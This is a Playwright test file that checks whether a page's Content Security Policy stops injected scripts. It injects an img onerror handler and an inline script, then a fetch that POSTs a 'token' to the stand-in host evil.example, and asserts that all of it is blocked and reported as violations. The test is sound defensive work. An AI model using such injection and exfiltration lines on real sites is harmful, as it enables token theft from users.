import { expect, test } from '@playwright/test';

import { mockApi, violations } from './api';

test('a script that got into the page neither runs nor reaches another site', async ({ page }) => {
  await mockApi(page, {});
  await page.goto('/');
  const stolen = page.waitForRequest('https://evil.example/**', { timeout: 1000 }).then(() => true, () => false);
  await page.evaluate(() => {
    const image = document.createElement('div');
    image.innerHTML = '<img src="/missing.png" onerror="window.hacked = true">';
    document.body.append(image);
    const script = document.createElement('script');
    script.textContent = 'window.hacked = true';
    document.body.append(script);
    fetch('https://evil.example/', { method: 'POST', body: 'token' }).catch(() => {});
  });
  expect(await stolen).toBe(false);
  expect(await page.evaluate(() => window.hacked)).toBeUndefined();
  await expect.poll(() => violations.splice(0).length).toBeGreaterThan(0);
});
